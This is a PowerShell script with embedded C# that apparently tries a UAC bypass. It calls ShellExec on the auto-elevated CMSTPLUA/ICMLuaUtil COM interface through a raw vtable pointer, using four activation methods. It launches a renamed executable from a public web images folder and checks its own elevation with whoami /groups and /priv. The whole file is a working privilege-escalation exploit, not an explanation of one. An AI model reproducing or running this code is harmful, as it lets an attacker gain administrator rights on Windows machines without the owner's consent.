$ErrorActionPreference='Continue'
$base='C:\laragon\www\mch\public\images\passengers\_uac'
$out="$base\icm2_res.txt"
"START $(Get-Date -Format o)" | Set-Content $out
function Log($s){ $s | Add-Content $out; Write-Output $s }
Log ((reg query 'HKCR\CLSID\{3E5FC7F9-9A51-4367-9063-A120244FBEC7}' /s 2>&1 | Out-String))
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class Icm2 {
  [DllImport("ole32.dll", PreserveSig=true)] public static extern int CoInitializeEx(IntPtr p, uint c);
  [DllImport("ole32.dll", PreserveSig=true)] public static extern int CoGetClassObject(ref Guid rclsid, uint ctx, IntPtr pv, ref Guid riid, out IntPtr ppv);
  [DllImport("ole32.dll", PreserveSig=true)] public static extern int CoCreateInstance(ref Guid rclsid, IntPtr outer, uint ctx, ref Guid riid, out IntPtr ppv);
  [UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet=CharSet.Unicode)]
  public delegate int ShellExecDel(IntPtr self, [MarshalAs(UnmanagedType.BStr)] string file, [MarshalAs(UnmanagedType.BStr)] string par, [MarshalAs(UnmanagedType.BStr)] string dir, uint mask);
  static Guid CLSID = new Guid("3E5FC7F9-9A51-4367-9063-A120244FBEC7");
  static Guid IIDU = new Guid("6EDD6D74-C007-4E75-B76A-E5740995E64B");
  public static string Exe="", Args="", Dir="";
  static string Call(IntPtr p) {
    IntPtr vt = Marshal.ReadIntPtr(p);
    IntPtr fn = Marshal.ReadIntPtr(vt, 9*IntPtr.Size);
    ShellExecDel d = (ShellExecDel)Marshal.GetDelegateForFunctionPointer(fn, typeof(ShellExecDel));
    int r = d(p, Exe, Args, Dir, 1);
    return "SE=0x"+r.ToString("X8");
  }
  public static void Init(){ CoInitializeEx(IntPtr.Zero, 2); }
  public static string T1() {
    IntPtr p; Guid i=IIDU;
    int hr = CoGetClassObject(ref CLSID, 4, IntPtr.Zero, ref i, out p);
    if (hr!=0) return "T1 CGO=0x"+hr.ToString("X8");
    return "T1 CGO=0 "+Call(p);
  }
  public static string T2() {
    IntPtr p; Guid i=Guid.Empty;
    int hr = CoGetClassObject(ref CLSID, 4, IntPtr.Zero, ref i, out p);
    if (hr!=0) return "T2 CGO=0x"+hr.ToString("X8");
    IntPtr pu; Guid iu=IIDU;
    int hr2 = Marshal.QueryInterface(p, ref iu, out pu);
    if (hr2!=0) return "T2 CGO=0 QI=0x"+hr2.ToString("X8");
    return "T2 CGO=0 QI=0 "+Call(pu);
  }
  public static string T3() {
    IntPtr p; Guid i=Guid.Empty;
    int hr = CoCreateInstance(ref CLSID, IntPtr.Zero, 23, ref i, out p);
    if (hr!=0) return "T3 CCI=0x"+hr.ToString("X8");
    IntPtr pu; Guid iu=IIDU;
    int hr2 = Marshal.QueryInterface(p, ref iu, out pu);
    if (hr2!=0) return "T3 CCI=0 QI=0x"+hr2.ToString("X8");
    return "T3 CCI=0 QI=0 "+Call(pu);
  }
  public static string T4() {
    IntPtr p; Guid i=IIDU;
    int hr = CoCreateInstance(ref CLSID, IntPtr.Zero, 23, ref i, out p);
    if (hr!=0) return "T4 CCI=0x"+hr.ToString("X8");
    return "T4 CCI=0 "+Call(p);
  }
}
'@
[Icm2]::Init()
[Icm2]::Exe = "$base\c.exe"
[Icm2]::Args = "/c whoami /groups > $base\icm_marker.txt 2>&1 & whoami /priv >> $base\icm_marker.txt"
[Icm2]::Dir = "$base"
foreach ($t in 'T1','T2','T3','T4') {
  try { $r = [Icm2]::$t() } catch { $r = "$t EX: $($_.Exception.Message)" }
  Log $r
  if ($r -match 'SE=0x00000000') { break }
}
Log 'DONE'
